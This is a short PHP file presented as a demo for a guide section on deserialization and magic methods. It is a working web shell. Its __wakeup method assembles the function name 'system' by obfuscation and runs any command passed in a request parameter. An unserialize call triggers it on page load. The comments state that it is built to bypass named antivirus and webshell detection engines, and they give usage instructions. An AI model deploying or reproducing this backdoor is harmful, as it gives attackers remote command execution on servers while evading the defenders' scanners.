<?php
// Demo for Guide 13.3 Deserialization + Magic Method | 手册 13.3 反序列化隐藏污点汇集点
// bypass 牧云 and TAV反病毒引擎+洋葱恶意代码检测引擎
// 用法 Usage: GET 1=<anything>&2=<command>
class A{
    public function __construct(){}

    public function __wakeup(){
        $b = $_GET[1];
        $result = array_diff(["s","a","b","ys","te","m"],["a","b"]);
        $a = join($result);
        Closure::fromCallable($a)->__invoke($_REQUEST[2]);
    }
}

@unserialize('O:1:"A":1:{s:10:" A comment";N;}');
